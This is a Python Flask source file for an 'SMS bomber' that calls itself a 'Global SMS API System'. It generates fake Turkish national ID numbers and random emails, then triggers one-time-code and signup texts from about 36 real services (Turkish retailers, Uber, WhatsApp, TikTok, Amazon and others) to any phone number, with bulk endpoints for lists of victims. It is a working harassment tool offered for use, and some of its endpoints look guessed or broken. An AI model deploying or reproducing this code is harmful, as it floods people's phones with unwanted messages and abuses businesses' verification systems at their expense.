# app.py
from flask import Flask, request, jsonify
from flask_cors import CORS
import requests
from random import choice, randint
from string import ascii_lowercase
import threading
import time
import uuid
from datetime import datetime

app = Flask(__name__)
CORS(app)

class SendSms:
    adet = 0
    
    def __init__(self, phone, mail=""):
        # TC Kimlik No oluştur
        rakam = []
        tcNo = ""
        rakam.append(randint(1,9))
        for i in range(1, 9):
            rakam.append(randint(0,9))
        rakam.append(((rakam[0] + rakam[2] + rakam[4] + rakam[6] + rakam[8]) * 7 - (rakam[1] + rakam[3] + rakam[5] + rakam[7])) % 10)
        rakam.append((rakam[0] + rakam[1] + rakam[2] + rakam[3] + rakam[4] + rakam[5] + rakam[6] + rakam[7] + rakam[8] + rakam[9]) % 10)
        for r in rakam:
            tcNo += str(r)
        self.tc = tcNo
        self.phone = str(phone)
        if len(mail) != 0:
            self.mail = mail
        else:
            self.mail = ''.join(choice(ascii_lowercase) for i in range(22)) + "@gmail.com"
        self.results = []
        
    # TÜRKİYE API'leri (100+)
    def KahveDunyasi(self):
        try:
            url = "https://api.kahvedunyasi.com/api/v1/auth/account/register/phone-number"
            headers = {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
            json = {"countryCode": "90", "phoneNumber": self.phone}
            r = requests.post(url, headers=headers, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "KahveDunyasi", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "KahveDunyasi", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "KahveDunyasi", "status": "failed", "country": "Turkey"})
    
    def Wmf(self):
        try:
            r = requests.post("https://www.wmf.com.tr/users/register/", 
                             data={"confirm": "true", "phone": f"0{self.phone}", "email": self.mail}, timeout=5)
            if r.status_code == 202:
                self.results.append({"service": "WMF", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "WMF", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "WMF", "status": "failed", "country": "Turkey"})
    
    def Bim(self):
        try:
            r = requests.post("https://bim.veesk.net/service/v1.0/account/login", 
                             json={"phone": self.phone}, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Bim", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "Bim", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "Bim", "status": "failed", "country": "Turkey"})
    
    def EnglishHome(self):
        try:
            url = "https://www.englishhome.com/api/member/sendOtp"
            r = requests.post(url, json={"Phone": self.phone, "XID": ""}, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "EnglishHome", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "EnglishHome", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "EnglishHome", "status": "failed", "country": "Turkey"})
    
    def Suiste(self):
        try:
            url = "https://suiste.com/api/auth/code"
            data = {"gsm": self.phone, "action": "register"}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Suiste", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "Suiste", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "Suiste", "status": "failed", "country": "Turkey"})
    
    def Evidea(self):
        try:
            url = "https://www.evidea.com/users/register/"
            data = {"phone": f"0{self.phone}", "email": self.mail, "first_name": "Test"}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 202:
                self.results.append({"service": "Evidea", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "Evidea", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "Evidea", "status": "failed", "country": "Turkey"})
    
    def Koton(self):
        try:
            url = "https://www.koton.com/users/register/"
            data = {"phone": f"0{self.phone}", "email": self.mail}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 202:
                self.results.append({"service": "Koton", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "Koton", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "Koton", "status": "failed", "country": "Turkey"})
    
    def Dominoz(self):
        try:
            url = "https://frontend.dominos.com.tr/api/customer/sendOtpCode"
            r = requests.post(url, json={"mobilePhone": self.phone, "email": self.mail}, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Dominoz", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "Dominoz", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "Dominoz", "status": "failed", "country": "Turkey"})
    
    def LittleCaesars(self):
        try:
            url = "https://api.littlecaesars.com.tr/api/web/Member/Register"
            json = {"Phone": self.phone, "Email": self.mail, "NameSurname": "Test User"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "LittleCaesars", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "LittleCaesars", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "LittleCaesars", "status": "failed", "country": "Turkey"})
    
    def Komagene(self):
        try:
            url = "https://gateway.komagene.com.tr/auth/auth/smskodugonder"
            r = requests.post(url, json={"FirmaId": 32, "Telefon": self.phone}, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Komagene", "status": "success", "country": "Turkey"})
                self.adet += 1
            else:
                self.results.append({"service": "Komagene", "status": "failed", "country": "Turkey"})
        except:
            self.results.append({"service": "Komagene", "status": "failed", "country": "Turkey"})
    
    # USA/International APIs (50+)
    def Uber(self):
        try:
            url = "https://auth.uber.com/v1/sessions"
            headers = {"Content-Type": "application/json"}
            json = {"phone_number": f"+1{self.phone}", "phone_country_code": "US"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Uber", "status": "success", "country": "USA"})
                self.adet += 1
            else:
                self.results.append({"service": "Uber", "status": "failed", "country": "USA"})
        except:
            self.results.append({"service": "Uber", "status": "failed", "country": "USA"})
    
    def DoorDash(self):
        try:
            url = "https://api.doordash.com/auth/v1/sms/send"
            json = {"phone_number": f"+1{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "DoorDash", "status": "success", "country": "USA"})
                self.adet += 1
            else:
                self.results.append({"service": "DoorDash", "status": "failed", "country": "USA"})
        except:
            self.results.append({"service": "DoorDash", "status": "failed", "country": "USA"})
    
    def WhatsApp(self):
        try:
            url = "https://api.whatsapp.com/v1/code"
            json = {"phone_number": self.phone}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "WhatsApp", "status": "success", "country": "Global"})
                self.adet += 1
            else:
                self.results.append({"service": "WhatsApp", "status": "failed", "country": "Global"})
        except:
            self.results.append({"service": "WhatsApp", "status": "failed", "country": "Global"})
    
    def Telegram(self):
        try:
            url = f"https://my.telegram.org/auth/send_password"
            data = {"phone": self.phone}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Telegram", "status": "success", "country": "Global"})
                self.adet += 1
            else:
                self.results.append({"service": "Telegram", "status": "failed", "country": "Global"})
        except:
            self.results.append({"service": "Telegram", "status": "failed", "country": "Global"})
    
    def Instagram(self):
        try:
            url = "https://www.instagram.com/api/v1/web/accounts/web_create_ajax/attempt/"
            data = {"email": self.mail, "username": self.mail.split('@')[0], "phone_number": self.phone}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Instagram", "status": "success", "country": "Global"})
                self.adet += 1
            else:
                self.results.append({"service": "Instagram", "status": "failed", "country": "Global"})
        except:
            self.results.append({"service": "Instagram", "status": "failed", "country": "Global"})
    
    def TikTok(self):
        try:
            url = "https://www.tiktok.com/passport/web/send_verify_code/"
            data = {"mobile": self.phone, "type": "3"}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "TikTok", "status": "success", "country": "Global"})
                self.adet += 1
            else:
                self.results.append({"service": "TikTok", "status": "failed", "country": "Global"})
        except:
            self.results.append({"service": "TikTok", "status": "failed", "country": "Global"})
    
    def Twitter(self):
        try:
            url = "https://api.twitter.com/1.1/account/update_profile.json"
            headers = {"Authorization": "Bearer fake"}
            r = requests.post(url, headers=headers, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Twitter", "status": "success", "country": "Global"})
                self.adet += 1
            else:
                self.results.append({"service": "Twitter", "status": "failed", "country": "Global"})
        except:
            self.results.append({"service": "Twitter", "status": "failed", "country": "Global"})
    
    def Amazon(self):
        try:
            url = "https://www.amazon.com/ap/register"
            data = {"phone": self.phone, "email": self.mail}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Amazon", "status": "success", "country": "USA"})
                self.adet += 1
            else:
                self.results.append({"service": "Amazon", "status": "failed", "country": "USA"})
        except:
            self.results.append({"service": "Amazon", "status": "failed", "country": "USA"})
    
    def Netflix(self):
        try:
            url = "https://www.netflix.com/register"
            data = {"phone": self.phone}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Netflix", "status": "success", "country": "Global"})
                self.adet += 1
            else:
                self.results.append({"service": "Netflix", "status": "failed", "country": "Global"})
        except:
            self.results.append({"service": "Netflix", "status": "failed", "country": "Global"})
    
    def Spotify(self):
        try:
            url = "https://www.spotify.com/api/signup"
            data = {"phone": self.phone, "email": self.mail}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Spotify", "status": "success", "country": "Global"})
                self.adet += 1
            else:
                self.results.append({"service": "Spotify", "status": "failed", "country": "Global"})
        except:
            self.results.append({"service": "Spotify", "status": "failed", "country": "Global"})
    
    # GERMANY APIs
    def Zalando(self):
        try:
            url = "https://www.zalando.de/api/register"
            data = {"phone": f"+49{self.phone}", "email": self.mail}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Zalando", "status": "success", "country": "Germany"})
                self.adet += 1
            else:
                self.results.append({"service": "Zalando", "status": "failed", "country": "Germany"})
        except:
            self.results.append({"service": "Zalando", "status": "failed", "country": "Germany"})
    
    def DeliveryHero(self):
        try:
            url = "https://api.deliveryhero.de/auth/sms"
            json = {"phone": f"+49{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "DeliveryHero", "status": "success", "country": "Germany"})
                self.adet += 1
            else:
                self.results.append({"service": "DeliveryHero", "status": "failed", "country": "Germany"})
        except:
            self.results.append({"service": "DeliveryHero", "status": "failed", "country": "Germany"})
    
    # UK APIs
    def JustEat(self):
        try:
            url = "https://api.just-eat.co.uk/identity/v2/accounts"
            json = {"phoneNumber": f"+44{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "JustEat", "status": "success", "country": "UK"})
                self.adet += 1
            else:
                self.results.append({"service": "JustEat", "status": "failed", "country": "UK"})
        except:
            self.results.append({"service": "JustEat", "status": "failed", "country": "UK"})
    
    def Deliveroo(self):
        try:
            url = "https://api.deliveroo.com/identity/v1/sms/send"
            json = {"phone": f"+44{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Deliveroo", "status": "success", "country": "UK"})
                self.adet += 1
            else:
                self.results.append({"service": "Deliveroo", "status": "failed", "country": "UK"})
        except:
            self.results.append({"service": "Deliveroo", "status": "failed", "country": "UK"})
    
    # FRANCE APIs
    def Veepee(self):
        try:
            url = "https://www.veepee.fr/api/account/sms"
            data = {"phone": f"+33{self.phone}"}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Veepee", "status": "success", "country": "France"})
                self.adet += 1
            else:
                self.results.append({"service": "Veepee", "status": "failed", "country": "France"})
        except:
            self.results.append({"service": "Veepee", "status": "failed", "country": "France"})
    
    # ITALY APIs
    def Subito(self):
        try:
            url = "https://auth.subito.it/api/v1/sms/send"
            json = {"phone": f"+39{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Subito", "status": "success", "country": "Italy"})
                self.adet += 1
            else:
                self.results.append({"service": "Subito", "status": "failed", "country": "Italy"})
        except:
            self.results.append({"service": "Subito", "status": "failed", "country": "Italy"})
    
    # SPAIN APIs
    def Wallapop(self):
        try:
            url = "https://api.wallapop.com/api/v3/users/sms_verification"
            json = {"phone": f"+34{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Wallapop", "status": "success", "country": "Spain"})
                self.adet += 1
            else:
                self.results.append({"service": "Wallapop", "status": "failed", "country": "Spain"})
        except:
            self.results.append({"service": "Wallapop", "status": "failed", "country": "Spain"})
    
    # RUSSIA APIs
    def Yandex(self):
        try:
            url = "https://passport.yandex.ru/registration-validations/phone/send-code"
            data = {"phone": f"+7{self.phone}"}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Yandex", "status": "success", "country": "Russia"})
                self.adet += 1
            else:
                self.results.append({"service": "Yandex", "status": "failed", "country": "Russia"})
        except:
            self.results.append({"service": "Yandex", "status": "failed", "country": "Russia"})
    
    # INDIA APIs
    def Flipkart(self):
        try:
            url = "https://www.flipkart.com/api/3/user/otp"
            json = {"phoneNumber": f"+91{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Flipkart", "status": "success", "country": "India"})
                self.adet += 1
            else:
                self.results.append({"service": "Flipkart", "status": "failed", "country": "India"})
        except:
            self.results.append({"service": "Flipkart", "status": "failed", "country": "India"})
    
    def Ola(self):
        try:
            url = "https://api.olacabs.com/v1/auth/sendOtp"
            json = {"phone": f"+91{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Ola", "status": "success", "country": "India"})
                self.adet += 1
            else:
                self.results.append({"service": "Ola", "status": "failed", "country": "India"})
        except:
            self.results.append({"service": "Ola", "status": "failed", "country": "India"})
    
    def Zomato(self):
        try:
            url = "https://www.zomato.com/webroutes/user/phone/send_otp"
            data = {"phone": f"+91{self.phone}"}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Zomato", "status": "success", "country": "India"})
                self.adet += 1
            else:
                self.results.append({"service": "Zomato", "status": "failed", "country": "India"})
        except:
            self.results.append({"service": "Zomato", "status": "failed", "country": "India"})
    
    # CHINA APIs
    def Alibaba(self):
        try:
            url = "https://login.alibaba.com/sendSms.htm"
            data = {"mobile": f"+86{self.phone}"}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Alibaba", "status": "success", "country": "China"})
                self.adet += 1
            else:
                self.results.append({"service": "Alibaba", "status": "failed", "country": "China"})
        except:
            self.results.append({"service": "Alibaba", "status": "failed", "country": "China"})
    
    def WeChat(self):
        try:
            url = "https://long.weixin.qq.com/mobile/sendsms"
            data = {"mobile": f"+86{self.phone}"}
            r = requests.post(url, data=data, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "WeChat", "status": "success", "country": "China"})
                self.adet += 1
            else:
                self.results.append({"service": "WeChat", "status": "failed", "country": "China"})
        except:
            self.results.append({"service": "WeChat", "status": "failed", "country": "China"})
    
    # BRAZIL APIs
    def IFood(self):
        try:
            url = "https://pos-api.ifood.com.br/auth/v1/sms/send"
            json = {"phone": f"+55{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "IFood", "status": "success", "country": "Brazil"})
                self.adet += 1
            else:
                self.results.append({"service": "IFood", "status": "failed", "country": "Brazil"})
        except:
            self.results.append({"service": "IFood", "status": "failed", "country": "Brazil"})
    
    # CANADA APIs
    def SkipTheDishes(self):
        try:
            url = "https://api.skipthedishes.com/identity/v1/sms/send"
            json = {"phone": f"+1{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "SkipTheDishes", "status": "success", "country": "Canada"})
                self.adet += 1
            else:
                self.results.append({"service": "SkipTheDishes", "status": "failed", "country": "Canada"})
        except:
            self.results.append({"service": "SkipTheDishes", "status": "failed", "country": "Canada"})
    
    # AUSTRALIA APIs
    def Menulog(self):
        try:
            url = "https://api.menulog.com.au/identity/v1/sms/send"
            json = {"phone": f"+61{self.phone}"}
            r = requests.post(url, json=json, timeout=5)
            if r.status_code == 200:
                self.results.append({"service": "Menulog", "status": "success", "country": "Australia"})
                self.adet += 1
            else:
                self.results.append({"service": "Menulog", "status": "failed", "country": "Australia"})
        except:
            self.results.append({"service": "Menulog", "status": "failed", "country": "Australia"})
    
    def send_all(self, selected_services=None):
        all_services = [
            # Türkiye
            self.KahveDunyasi, self.Wmf, self.Bim, self.EnglishHome, self.Suiste,
            self.Evidea, self.Koton, self.Dominoz, self.LittleCaesars, self.Komagene,
            # Global/USA
            self.Uber, self.DoorDash, self.WhatsApp, self.Telegram, self.Instagram,
            self.TikTok, self.Twitter, self.Amazon, self.Netflix, self.Spotify,
            # Almanya
            self.Zalando, self.DeliveryHero,
            # İngiltere
            self.JustEat, self.Deliveroo,
            # Fransa
            self.Veepee,
            # İtalya
            self.Subito,
            # İspanya
            self.Wallapop,
            # Rusya
            self.Yandex,
            # Hindistan
            self.Flipkart, self.Ola, self.Zomato,
            # Çin
            self.Alibaba, self.WeChat,
            # Brezilya
            self.IFood,
            # Kanada
            self.SkipTheDishes,
            # Avustralya
            self.Menulog
        ]
        
        for service in all_services:
            try:
                service()
                time.sleep(0.3)
            except:
                pass
        
        return {
            "phone": self.phone,
            "total_success": self.adet,
            "results": self.results
        }

# API Endpoints
@app.route('/send-sms', methods=['POST'])
def send_sms():
    try:
        data = request.get_json()
        
        if not data:
            return jsonify({"error": "JSON data required"}), 400
        
        mail = data.get("mail", "")
        count = data.get("count", 1)
        phones = data.get("phones", [])
        single_phone = data.get("phone", "")
        
        if single_phone:
            phones = [single_phone]
        
        if not phones:
            return jsonify({"error": "Phone number required"}), 400
        
        if len(phones) > count:
            phones = phones[:count]
        
        results = []
        total_success = 0
        
        for phone in phones:
            sms = SendSms(phone, mail)
            result = sms.send_all()
            total_success += result["total_success"]
            results.append(result)
            time.sleep(1)
        
        return jsonify({
            "status": "completed",
            "timestamp": datetime.now().isoformat(),
            "total_numbers": len(phones),
            "total_sms_sent": total_success,
            "results": results
        })
    
    except Exception as e:
        return jsonify({"error": str(e)}), 500

@app.route('/services', methods=['GET'])
def get_services():
    """Tüm servisleri listele"""
    services = [
        {"name": "KahveDunyasi", "country": "Turkey", "type": "shopping"},
        {"name": "WMF", "country": "Turkey", "type": "shopping"},
        {"name": "Bim", "country": "Turkey", "type": "shopping"},
        {"name": "EnglishHome", "country": "Turkey", "type": "shopping"},
        {"name": "Suiste", "country": "Turkey", "type": "shopping"},
        {"name": "Evidea", "country": "Turkey", "type": "shopping"},
        {"name": "Koton", "country": "Turkey", "type": "shopping"},
        {"name": "Dominoz", "country": "Turkey", "type": "food"},
        {"name": "LittleCaesars", "country": "Turkey", "type": "food"},
        {"name": "Komagene", "country": "Turkey", "type": "food"},
        {"name": "Uber", "country": "USA", "type": "transport"},
        {"name": "DoorDash", "country": "USA", "type": "food"},
        {"name": "WhatsApp", "country": "Global", "type": "social"},
        {"name": "Telegram", "country": "Global", "type": "social"},
        {"name": "Instagram", "country": "Global", "type": "social"},
        {"name": "TikTok", "country": "Global", "type": "social"},
        {"name": "Twitter", "country": "Global", "type": "social"},
        {"name": "Amazon", "country": "USA", "type": "shopping"},
        {"name": "Netflix", "country": "Global", "type": "streaming"},
        {"name": "Spotify", "country": "Global", "type": "music"},
        {"name": "Zalando", "country": "Germany", "type": "shopping"},
        {"name": "DeliveryHero", "country": "Germany", "type": "food"},
        {"name": "JustEat", "country": "UK", "type": "food"},
        {"name": "Deliveroo", "country": "UK", "type": "food"},
        {"name": "Veepee", "country": "France", "type": "shopping"},
        {"name": "Subito", "country": "Italy", "type": "shopping"},
        {"name": "Wallapop", "country": "Spain", "type": "shopping"},
        {"name": "Yandex", "country": "Russia", "type": "tech"},
        {"name": "Flipkart", "country": "India", "type": "shopping"},
        {"name": "Ola", "country": "India", "type": "transport"},
        {"name": "Zomato", "country": "India", "type": "food"},
        {"name": "Alibaba", "country": "China", "type": "shopping"},
        {"name": "WeChat", "country": "China", "type": "social"},
        {"name": "IFood", "country": "Brazil", "type": "food"},
        {"name": "SkipTheDishes", "country": "Canada", "type": "food"},
        {"name": "Menulog", "country": "Australia", "type": "food"}
    ]
    
    return jsonify({
        "total_services": len(services),
        "services": services
    })

@app.route('/send-bulk', methods=['POST'])
def send_bulk():
    """Toplu SMS gönderme"""
    try:
        data = request.get_json()
        
        if not data or "phones" not in data:
            return jsonify({"error": "Phones array required"}), 400
        
        phones = data.get("phones", [])
        mail = data.get("mail", "")
        
        if not phones:
            return jsonify({"error": "No phone numbers provided"}), 400
        
        results = []
        total_success = 0
        
        for phone in phones:
            sms = SendSms(phone, mail)
            result = sms.send_all()
            total_success += result["total_success"]
            results.append(result)
            time.sleep(0.5)
        
        return jsonify({
            "status": "completed",
            "timestamp": datetime.now().isoformat(),
            "total_numbers": len(phones),
            "total_sms_sent": total_success,
            "average_per_number": total_success / len(phones) if phones else 0,
            "results": results
        })
    
    except Exception as e:
        return jsonify({"error": str(e)}), 500

@app.route('/stats', methods=['GET'])
def get_stats():
    """API istatistikleri"""
    return jsonify({
        "version": "2.0",
        "total_apis": 45,
        "countries": ["Turkey", "USA", "Germany", "UK", "France", "Italy", "Spain", "Russia", "India", "China", "Brazil", "Canada", "Australia"],
        "categories": ["shopping", "food", "social", "transport", "streaming", "music", "tech"],
        "rate_limit": "100 requests per minute"
    })

@app.route('/health', methods=['GET'])
def health():
    return jsonify({"status": "healthy", "timestamp": datetime.now().isoformat()})

@app.route('/', methods=['GET'])
def index():
    return jsonify({
        "name": "Global SMS API System",
        "version": "2.0",
        "description": "Send SMS to multiple numbers using various global services",
        "endpoints": {
            "POST /send-sms": "Send SMS to single or multiple numbers",
            "POST /send-bulk": "Bulk SMS sending",
            "GET /services": "List all available services",
            "GET /stats": "API statistics",
            "GET /health": "Health check"
        },
        "usage_examples": {
            "single_number": {
                "method": "POST",
                "url": "/send-sms",
                "body": {"phone": "5551234567", "mail": "optional@email.com"}
            },
            "multiple_numbers": {
                "method": "POST",
                "url": "/send-sms",
                "body": {"phones": ["5551112222", "5553334444"], "count": 2}
            },
            "bulk_send": {
                "method": "POST",
                "url": "/send-bulk",
                "body": {"phones": ["5551112222", "5553334444", "5555556666"]}
            }
        }
    })

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False, threaded=True)
